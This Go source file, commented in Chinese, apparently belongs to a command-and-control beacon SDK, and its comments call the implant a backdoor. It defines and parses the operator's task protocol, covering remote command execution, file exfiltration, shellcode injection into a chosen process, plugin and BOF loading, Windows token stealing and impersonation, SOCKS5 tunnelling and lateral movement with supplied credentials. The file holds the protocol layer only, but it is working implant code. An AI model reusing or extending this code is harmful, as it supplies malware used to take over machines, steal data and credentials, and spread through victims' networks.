package beaconsdk

import (
	"fmt"
	"strconv"
	"strings"
)

// TaskType 是任务类型标识。类型字面量由 master 拼进任务报文的 type 字段，
// 监听器原样中转，beacon 按类型分派执行。
type TaskType string

// 任务类型全集。内容格式的事实来源是 openspec/specs/beacon-protocol 与
// docs/rpc-spec.md §7.5；本文件按其逐段实现，改动任务格式必须同步这里。
const (
	// TaskExit 要求主机下线：内容为空，beacon 回报后退出。
	TaskExit TaskType = "0x001"
	// TaskSetSleep 调整心跳间隔：内容为新的基础 sleep 秒数。
	TaskSetSleep TaskType = "0x002"
	// TaskCommand 执行命令：内容为命令串。
	TaskCommand TaskType = "0xA1"
	// TaskProcessList 回报进程列表：内容为空（v2 JSON 见 ProcListV2）。
	TaskProcessList TaskType = "0xA2"
	// TaskClone 进程克隆（Windows x64，caps proc_clone_v1）：五段，见 PayloadFetch。
	TaskClone TaskType = "0xA3"
	// TaskListDir 列目录：内容为目录路径。
	TaskListDir TaskType = "0xA4"
	// TaskDeliver 投递文件到主机（0xA5）：四段，见 Deliver。
	TaskDeliver TaskType = "0xA5"
	// TaskExfil 从主机回传文件（0xA6）：三段，见 Exfil。
	TaskExfil TaskType = "0xA6"
	// TaskDeleteFile 删除文件：内容为文件路径。
	TaskDeleteFile TaskType = "0xA7"
	// TaskLoadPlugin 加载插件（0xA8）：五段，见 PluginLoad。
	TaskLoadPlugin TaskType = "0xA8"
	// TaskCompress 压缩：内容为「路径,新名」（逗号分隔）。
	TaskCompress TaskType = "0xA9"
	// TaskKillProcess 终止进程（caps proc_kill_v1）：内容为十进制 PID。
	TaskKillProcess TaskType = "0xAA"
	// TaskRename 重命名：内容为「路径,新路径」（逗号分隔）。
	TaskRename TaskType = "0xB0"
	// TaskMakeDir 建目录：内容为目录路径。
	TaskMakeDir TaskType = "0xB1"
	// TaskExecFile 执行程序：两段，见 ExecFile。
	TaskExecFile TaskType = "0xB2"
	// TaskTerminal 超级终端（0xB3，caps dp_key_v1）：三段，见 Terminal。
	TaskTerminal TaskType = "0xB3"
	// TaskInject 注入 Shellcode（0xB4，caps proc_inject_v1）：五段，见 PayloadFetch。
	TaskInject TaskType = "0xB4"
	// TaskForward 端口转发（0xB5，caps proxy_stream_key_v1）：六段（兼容旧四段），
	// 见 Forward。mode=socks5 另需 proxy_socks_v1；transport=lateral 另需 proxy_relay_v1。
	TaskForward TaskType = "0xB5"
	// TaskRelayLink 建立横向中继（0xB6，caps lateral_parent_v1）：见 Relay。
	TaskRelayLink TaskType = "0xB6"
	// TaskRelayUnlink 断开横向中继（0xB7）：内容为 link_id。
	TaskRelayUnlink TaskType = "0xB7"
	// TaskLateralExec 横向投递（0xB8）：见 LateralExec。
	TaskLateralExec TaskType = "0xB8"
	// TaskTokenOps 令牌操纵（0xB9，Windows，caps token_ops_v1）：见 TokenAction。
	TaskTokenOps TaskType = "0xB9"
	// TaskPluginControl 插件治理（0xAB，caps plugin_ctl_v1）：见 PluginControl。
	TaskPluginControl TaskType = "0xAB"
)

// UnsupportedNotice 是未实现 / 未声明任务类型的统一回报文案。
// 不认识的任务类型 MUST 回报该文案并继续运行，不能静默丢弃或退出进程。
const UnsupportedNotice = "不支持该功能"

// Task 是监听器送达的一条任务。JSON 形状与内置后门的 TaskHost 一致：
// time 是结果回写用的唯一令牌（监听器生成、beacon 原样回带）。
type Task struct {
	ID      string   `json:"id"`
	Type    TaskType `json:"type"`
	Time    int64    `json:"time"`
	Content string   `json:"task_content"`
}

// Deliver 是 0xA5 投递文件到主机的内容：
//
//	文件节点数据面地址|临时拉取凭据|落地文件名|目标目录
//
// 落地文件名已由 master 归一为单段名。凭据 MUST NOT 出现在任何结果回显里。
type Deliver struct {
	Server     string
	Credential string
	Filename   string
	TargetDir  string
}

// ParseDeliver 解析 0xA5 内容。
func ParseDeliver(content string) (Deliver, error) {
	parts := strings.SplitN(content, "|", 4)
	if len(parts) < 4 {
		return Deliver{}, segError("0xA5", 4, len(parts))
	}
	return Deliver{Server: parts[0], Credential: parts[1], Filename: parts[2], TargetDir: parts[3]}, nil
}

// Exfil 是 0xA6 从主机回传文件的内容：
//
//	文件节点数据面地址|临时推送凭据|目标文件路径
type Exfil struct {
	Server     string
	Credential string
	TargetPath string
}

// ParseExfil 解析 0xA6 内容。
func ParseExfil(content string) (Exfil, error) {
	parts := strings.SplitN(content, "|", 3)
	if len(parts) < 3 {
		return Exfil{}, segError("0xA6", 3, len(parts))
	}
	return Exfil{Server: parts[0], Credential: parts[1], TargetPath: parts[2]}, nil
}

// PluginLoad 是 0xA8 加载插件的内容：
//
//	文件节点数据面地址|临时拉取凭据|文件类型|执行方式|参数
//
// 文件类型为 bof 时第四、五段承载入口符号与 base64(bof_pack)；参数段允许
// 包含「|」，解析时第 5 段之后不再切分。
type PluginLoad struct {
	Server     string
	Credential string
	FileType   string
	ExecMode   string
	Params     string
}

// ParsePluginLoad 解析 0xA8 内容（参数段保留管道符）。
func ParsePluginLoad(content string) (PluginLoad, error) {
	parts := strings.SplitN(content, "|", 5)
	if len(parts) < 5 {
		return PluginLoad{}, segError("0xA8", 5, len(parts))
	}
	return PluginLoad{Server: parts[0], Credential: parts[1], FileType: parts[2], ExecMode: parts[3], Params: parts[4]}, nil
}

// PayloadFetch 是 0xA3 进程克隆与 0xB4 注入 Shellcode 的同构内容：
//
//	文件节点数据面地址|HTTP 拉取路由|临时拉取凭据|PID|载荷 sha256
//
// 拉取 MUST 走第 2 段路由（不是编译期配置里的任何路由），对原始 hex 文本校验
// 第 5 段 sha256 后才解码执行。PID 对 0xB4 是注入目标进程、对 0xA3 是克隆模板
// 进程。凭据 / 路由 / sha256 MUST NOT 出现在结果回显里。
type PayloadFetch struct {
	Server     string
	Route      string
	Credential string
	PID        string
	SHA256     string
}

// ParsePayloadFetch 解析 0xA3 / 0xB4 内容。
func ParsePayloadFetch(content string) (PayloadFetch, error) {
	parts := strings.SplitN(content, "|", 5)
	if len(parts) < 5 {
		return PayloadFetch{}, segError("0xA3/0xB4", 5, len(parts))
	}
	return PayloadFetch{Server: parts[0], Route: parts[1], Credential: parts[2], PID: parts[3], SHA256: parts[4]}, nil
}

// PIDInt 返回 PayloadFetch.PID 的数值形式。
func (p PayloadFetch) PIDInt() (int, error) {
	pid, err := strconv.Atoi(strings.TrimSpace(p.PID))
	if err != nil || pid <= 0 {
		return 0, fmt.Errorf("PID 非法：%q", p.PID)
	}
	return pid, nil
}

// Terminal 是 0xB3 超级终端的内容：
//
//	终端节点 ws 地址|32 位十六进制会话密钥|可执行路径
//
// 会话密钥由 pty_worker 按会话铸发、单次使用、短 TTL；终端节点接入密钥绝不
// 出现在任务内容里。beacon 直连第 1 段地址（字节流不经 master）。
type Terminal struct {
	WSAddr     string
	SessionKey string
	ExecPath   string
}

// ParseTerminal 解析 0xB3 内容。
func ParseTerminal(content string) (Terminal, error) {
	parts := strings.SplitN(content, "|", 3)
	if len(parts) < 3 {
		return Terminal{}, segError("0xB3", 3, len(parts))
	}
	return Terminal{WSAddr: parts[0], SessionKey: parts[1], ExecPath: parts[2]}, nil
}

// Forward 是 0xB5 端口转发的内容：
//
//	代理节点控制 ws 地址|16 位转发 key|目标地址或 -|转发 ID|模式|传输
//
// 第 5/6 段可缺省（兼容旧四段格式）：缺省 mode=port、transport=direct，语义
// 与存量完全一致。mode=socks5 时第 3 段固定为 "-"，真实目标由控制帧
// open|<token>|<stream_key>|<target> 动态下发；transport=lateral 时控制与每条
// 数据 WebSocket 都经横向链路的 OPEN(connect) 字节流承载，不再直拨代理节点。
//
// beacon 主动出站连接控制隧道（hello|proxyv1|<版本> → ready），收到 open 帧后
// 先拨目标（固定目标或动态目标）、再开数据 WebSocket。
type Forward struct {
	ControlWS  string
	ForwardKey string
	Target     string
	ForwardID  string
	// Mode 是目标模式：port（固定目标，缺省）或 socks5（RFC1928 动态目标）。
	Mode string
	// Transport 是数据面传输：direct（beacon 直拨代理节点，缺省）或 lateral
	// （经横向链路 OPEN(connect) 中转，仅内网叶子后门可用）。
	Transport string
}

// Forward 的模式与传输取值（第 5/6 段枚举），与 proxy_worker 侧一致。
const (
	// ForwardModePort：固定目标转发，行为与旧四段 0xB5 一致。
	ForwardModePort = "port"
	// ForwardModeSOCKS5：动态目标转发，目标由 open 控制帧第 4 段下发。
	ForwardModeSOCKS5 = "socks5"
	// ForwardTransportDirect：beacon 直拨代理节点控制/数据 WebSocket（缺省）。
	ForwardTransportDirect = "direct"
	// ForwardTransportLateral：经横向链路 OPEN(connect) 字节流承载 WebSocket。
	ForwardTransportLateral = "lateral"
)

// ParseForward 解析 0xB5 内容（兼容旧四段格式：第 5/6 段缺省 port/direct）。
func ParseForward(content string) (Forward, error) {
	parts := strings.SplitN(content, "|", 6)
	if len(parts) < 4 {
		return Forward{}, segError("0xB5", 4, len(parts))
	}
	f := Forward{
		ControlWS:  parts[0],
		ForwardKey: parts[1],
		Target:     parts[2],
		ForwardID:  parts[3],
		Mode:       ForwardModePort,
		Transport:  ForwardTransportDirect,
	}
	if len(parts) >= 5 {
		if v := strings.TrimSpace(parts[4]); v != "" {
			f.Mode = v
		}
	}
	if len(parts) >= 6 {
		if v := strings.TrimSpace(parts[5]); v != "" {
			f.Transport = v
		}
	}
	switch f.Mode {
	case ForwardModePort, ForwardModeSOCKS5:
	default:
		return Forward{}, fmt.Errorf("0xB5 未知目标模式：%q", f.Mode)
	}
	switch f.Transport {
	case ForwardTransportDirect, ForwardTransportLateral:
	default:
		return Forward{}, fmt.Errorf("0xB5 未知数据面传输：%q", f.Transport)
	}
	return f, nil
}

// ForwardOpen 是 0xB5 控制隧道的 open 控制帧解析结果：
//
//	open|<stream_token>|<stream_key>[|<动态目标或密文格式版本>][|<密文格式版本>]
//
// 段数随模式与密文协商结果变化：
//   - mode=port：open|token|stream_key，协商 v3 时追加第 4 段密文格式版本；
//   - mode=socks5：open|token|stream_key|target，协商 v3 时追加第 5 段版本。
//
// Target 为空表示使用 0xB5 任务内容里的固定目标（兼容固定目标转发）。
type ForwardOpen struct {
	Token     string
	StreamKey string
	Target    string
	// CipherVer 是控制帧可选的密文格式版本（0 表示旧格式 / 未声明）。
	CipherVer int
}

// ParseForwardOpen 解析 open 控制帧。mode 取 0xB5 的 Forward.Mode：socks5 时
// 第 4 段是动态目标、第 5 段是可选的密文格式版本；port 时第 4 段是可选的密文
// 格式版本。帧格式非法时返回错误，调用端应按协议回 error|<token>|<原因>。
func ParseForwardOpen(frame, mode string) (ForwardOpen, error) {
	text, ok := strings.CutPrefix(frame, "open|")
	if !ok {
		return ForwardOpen{}, fmt.Errorf("不是 open 控制帧：%q", frame)
	}
	parts := strings.Split(text, "|")
	if len(parts) < 2 || parts[0] == "" || parts[1] == "" {
		return ForwardOpen{}, fmt.Errorf("open 控制帧段数不足或令牌为空：%q", frame)
	}
	o := ForwardOpen{Token: parts[0], StreamKey: parts[1]}
	if mode == ForwardModeSOCKS5 {
		if len(parts) >= 3 {
			o.Target = strings.TrimSpace(parts[2])
		}
		if len(parts) >= 4 {
			o.CipherVer = intArgOr(parts[3], 0)
		}
		return o, nil
	}
	if len(parts) >= 3 {
		o.CipherVer = intArgOr(parts[2], 0)
	}
	return o, nil
}

// Relay 是 0xB6 建立横向链路中继的内容。两种载体形式：
//
//	xtl1|ws|<中继 ws 地址>|<relay_key>|<link_id>|<传输>|<方向>|<父级地址>|<超时秒>|<重试间隔秒>
//	xtl1|stream|-|<link_id>|<传输>|<方向>|<父级地址>|<超时秒>|<重试间隔秒>
//
// ws 形式：父级先连中继 WebSocket，再拨/听叶子传输；stream 形式（父级自身也是
// 内网叶子时使用）没有中继 ws 与 relay_key，第 3 段为占位 "-"：父级改在自己
// 上行链路上 OPEN(relay, link_id) 得到中继字节流，再拨/听叶子传输。
// 另兼容无占位段的 8 段写法：xtl1|stream|<link_id>|<传输>|<方向>|<父级地址>|<超时>|<重试>。
//
// 父级只做字节搬运：中继通道与叶子传输之间双向 copy，不解析 xt-lateral/v1
// 帧、不做 AEAD、不持有 link_key。传输取 smb/tcp，方向取 bind/reverse。
type Relay struct {
	// Form 是中继载体：ws（中继 WebSocket）或 stream（上行链路 relay 流）。
	Form           string
	RelayWS        string
	RelayKey       string
	LinkID         string
	Transport      string
	Direction      string
	Address        string
	TimeoutSeconds int
	RetrySeconds   int
}

// Relay 的中继载体形式取值（0xB6 第 2 段）。
const (
	// RelayFormWS：连监听器中继端点，承载中继通道（旧格式，需 relay_key）。
	RelayFormWS = "ws"
	// RelayFormStream：父级用自己上行链路的 OPEN(relay, link_id) 作中继通道。
	RelayFormStream = "stream"
)

// ParseRelay 解析 0xB6 内容（ws 与 stream 两种形式）。
func ParseRelay(content string) (Relay, error) {
	parts := strings.Split(content, "|")
	if len(parts) < 2 || parts[0] != "xtl1" {
		return Relay{}, fmt.Errorf("0xB6 任务内容前缀非法：期望 xtl1|…，实际 %d 段", len(parts))
	}
	switch parts[1] {
	case RelayFormWS:
		if len(parts) < 9 {
			return Relay{}, fmt.Errorf("0xB6 ws 形式段数不足：期望至少 9 段，实际 %d 段", len(parts))
		}
		r := Relay{
			Form:      RelayFormWS,
			RelayWS:   parts[2],
			RelayKey:  parts[3],
			LinkID:    parts[4],
			Transport: parts[5],
			Direction: parts[6],
			Address:   parts[7],
		}
		r.TimeoutSeconds = intArgOr(parts[8], 600)
		r.RetrySeconds = 5
		if len(parts) > 9 {
			r.RetrySeconds = intArgOr(parts[9], 5)
		}
		return r, nil
	case RelayFormStream:
		// 第 3 段可能是 relay_ws 占位 "-"（9 段形式），也可能直接是 link_id（8 段兼容形式）。
		base := 2
		if len(parts) >= 9 && strings.TrimSpace(parts[2]) == "-" {
			base = 3
		}
		if len(parts) < base+6 {
			return Relay{}, fmt.Errorf("0xB6 stream 形式段数不足：实际 %d 段", len(parts))
		}
		r := Relay{
			Form:      RelayFormStream,
			LinkID:    parts[base],
			Transport: parts[base+1],
			Direction: parts[base+2],
			Address:   parts[base+3],
		}
		r.TimeoutSeconds = intArgOr(parts[base+4], 600)
		r.RetrySeconds = 5
		if len(parts) > base+5 {
			r.RetrySeconds = intArgOr(parts[base+5], 5)
		}
		return r, nil
	default:
		return Relay{}, fmt.Errorf("0xB6 未知中继载体形式：%q", parts[1])
	}
}

// ParseRelayClose 解析 0xB7 内容（仅 link_id）。
func ParseRelayClose(content string) (string, error) {
	linkID := strings.TrimSpace(content)
	if linkID == "" || strings.Contains(linkID, "|") {
		return "", fmt.Errorf("0xB7 任务内容非法：期望单个 link_id，实际 %q", content)
	}
	return linkID, nil
}

// LateralExec 是 0xB8 横向投递的内容：
//
//	xtle1|技术|目标|凭据|数据面地址|拉取路由|PULL 凭据|文件名|sha256|目标侧名|cleanup|link_id|extra(ssh 端口)
//
// 凭据形态为 pw:<b64(user)>:<b64(pass)> 或 token:（仅 Windows psexec）；
// 凭据与 PULL 段在监听器落库时已掩码，beacon 的结果回显同样不得含凭据。
type LateralExec struct {
	Technique      string
	Target         string
	Credential     string
	Server         string
	Route          string
	PullCredential string
	Filename       string
	SHA256         string
	RemoteName     string
	Cleanup        string
	LinkID         string
	ExtraPort      string
}

// ParseLateralExec 解析 0xB8 内容。
func ParseLateralExec(content string) (LateralExec, error) {
	parts := strings.Split(content, "|")
	if len(parts) < 13 || parts[0] != "xtle1" {
		return LateralExec{}, fmt.Errorf("0xB8 任务内容段数或前缀非法：期望 xtle1|… 13 段，实际 %d 段", len(parts))
	}
	return LateralExec{
		Technique:      parts[1],
		Target:         parts[2],
		Credential:     parts[3],
		Server:         parts[4],
		Route:          parts[5],
		PullCredential: parts[6],
		Filename:       parts[7],
		SHA256:         parts[8],
		RemoteName:     parts[9],
		Cleanup:        parts[10],
		LinkID:         parts[11],
		ExtraPort:      parts[12],
	}, nil
}

// TokenAction 是 0xB9 令牌操纵的内容。子动作取值：
//
//	steal|<pid> / make|<b64(user)>|<b64(pass)>|<logontype> / revert / status
//
// 仅 Windows（caps token_ops_v1）；结果只含身份与 PID，绝不回显口令。
type TokenAction struct {
	Action  string
	PID     string
	UserB64 string
	PassB64 string
	// LogonType 为 make 子动作的登录类型：netonly（缺省，仅网络凭据）或 interactive。
	LogonType string
}

// make / steal 等子动作字面量。
const (
	TokenActionSteal  = "steal"
	TokenActionMake   = "make"
	TokenActionRevert = "revert"
	TokenActionStatus = "status"

	// TokenLogonNetOnly 是 make 的缺省登录类型（LOGON32_LOGON_NEW_CREDENTIALS）。
	TokenLogonNetOnly = "netonly"
	// TokenLogonInteractive 是 make 的交互登录类型（LOGON32_LOGON_INTERACTIVE）。
	TokenLogonInteractive = "interactive"
)

// ParseTokenAction 解析 0xB9 内容。
func ParseTokenAction(content string) (TokenAction, error) {
	parts := strings.Split(content, "|")
	if len(parts) == 0 || parts[0] == "" {
		return TokenAction{}, fmt.Errorf("0xB9 任务内容非法：缺少子动作")
	}
	a := TokenAction{Action: parts[0]}
	switch a.Action {
	case TokenActionSteal:
		if len(parts) < 2 || strings.TrimSpace(parts[1]) == "" {
			return TokenAction{}, fmt.Errorf("0xB9 steal 缺少 PID")
		}
		a.PID = parts[1]
	case TokenActionMake:
		if len(parts) < 3 {
			return TokenAction{}, fmt.Errorf("0xB9 make 缺少用户名/口令")
		}
		a.UserB64, a.PassB64 = parts[1], parts[2]
		if len(parts) > 3 {
			a.LogonType = strings.TrimSpace(parts[3])
		}
		if a.LogonType == "" {
			a.LogonType = TokenLogonNetOnly
		}
		if a.LogonType != TokenLogonNetOnly && a.LogonType != TokenLogonInteractive && a.LogonType != "new_credentials" {
			return TokenAction{}, fmt.Errorf("0xB9 未知登录类型：%q", a.LogonType)
		}
	case TokenActionRevert, TokenActionStatus:
	default:
		return TokenAction{}, fmt.Errorf("0xB9 未知子动作 %q", a.Action)
	}
	return a, nil
}

// PluginControl 是 0xAB 插件治理的内容。子动作取值：
//
//	list / kill|<十进制插件编号>
//
// 编号是 beacon 进程内单调递增的运行中插件编号（从 1 起、重启归零）。
// list 结果为 {"running":[...]} JSON；kill 结果为人读文案，被终止插件的
// 原 0xA8 任务结果回带部分输出与终止说明。内容无凭据，无需脱敏。
type PluginControl struct {
	Action string
	Plugin uint32
}

// PluginControl 子动作字面量。
const (
	// PluginControlList 列出运行中插件。
	PluginControlList = "list"
	// PluginControlKill 终止指定编号的运行中插件。
	PluginControlKill = "kill"
)

// ParsePluginControl 解析 0xAB 内容。
func ParsePluginControl(content string) (PluginControl, error) {
	parts := strings.Split(content, "|")
	if len(parts) == 0 || parts[0] == "" {
		return PluginControl{}, fmt.Errorf("0xAB 任务内容非法：缺少子动作")
	}
	c := PluginControl{Action: parts[0]}
	switch c.Action {
	case PluginControlList:
		if len(parts) != 1 {
			return PluginControl{}, fmt.Errorf("0xAB list 不接受子参数：%q", content)
		}
	case PluginControlKill:
		if len(parts) != 2 {
			return PluginControl{}, fmt.Errorf("0xAB kill 需要插件编号：%q", content)
		}
		id, err := strconv.ParseUint(strings.TrimSpace(parts[1]), 10, 32)
		if err != nil || id == 0 {
			return PluginControl{}, fmt.Errorf("0xAB 插件编号非法：%q", parts[1])
		}
		c.Plugin = uint32(id)
	default:
		return PluginControl{}, fmt.Errorf("0xAB 未知子动作 %q", c.Action)
	}
	return c, nil
}

// ExecFile 是 0xB2 执行程序的内容：路径|参数。
type ExecFile struct {
	Path string
	Args string
}

// ParseExecFile 解析 0xB2 内容。
func ParseExecFile(content string) (ExecFile, error) {
	parts := strings.SplitN(content, "|", 2)
	if len(parts) < 2 {
		return ExecFile{}, segError("0xB2", 2, len(parts))
	}
	return ExecFile{Path: parts[0], Args: parts[1]}, nil
}

// Compress 是 0xA9 压缩的内容：路径,新名（逗号分隔）。
type Compress struct {
	Path    string
	NewName string
}

// ParseCompress 解析 0xA9 内容。
func ParseCompress(content string) (Compress, error) {
	parts := strings.SplitN(content, ",", 2)
	if len(parts) < 2 {
		return Compress{}, segError("0xA9", 2, len(parts))
	}
	return Compress{Path: parts[0], NewName: parts[1]}, nil
}

// Rename 是 0xB0 重命名的内容：路径,新路径（逗号分隔）。
type Rename struct {
	Path    string
	NewPath string
}

// ParseRename 解析 0xB0 内容。
func ParseRename(content string) (Rename, error) {
	parts := strings.SplitN(content, ",", 2)
	if len(parts) < 2 {
		return Rename{}, segError("0xB0", 2, len(parts))
	}
	return Rename{Path: parts[0], NewPath: parts[1]}, nil
}

// ParseSleepSeconds 解析 0x002 内容（新的基础 sleep 秒数，最小 1 秒）。
func ParseSleepSeconds(content string) (int, error) {
	v, err := strconv.Atoi(strings.TrimSpace(content))
	if err != nil || v < 1 {
		return 0, fmt.Errorf("0x002 心跳秒数非法：%q", content)
	}
	return v, nil
}

// ParsePID 解析 0xAA 终止进程内容（十进制 PID）。
func ParsePID(content string) (int, error) {
	v, err := strconv.Atoi(strings.TrimSpace(content))
	if err != nil || v <= 0 {
		return 0, fmt.Errorf("PID 非法：%q", content)
	}
	return v, nil
}

// segError 构造「段数不足」的统一错误：指明任务类型与期望段数。
func segError(taskType string, want, got int) error {
	return fmt.Errorf("%s 任务内容段数不足：期望 %d 段，实际 %d 段", taskType, want, got)
}

// intArgOr 解析整型段，失败取缺省值。
func intArgOr(s string, def int) int {
	v, err := strconv.Atoi(strings.TrimSpace(s))
	if err != nil || v <= 0 {
		return def
	}
	return v
}
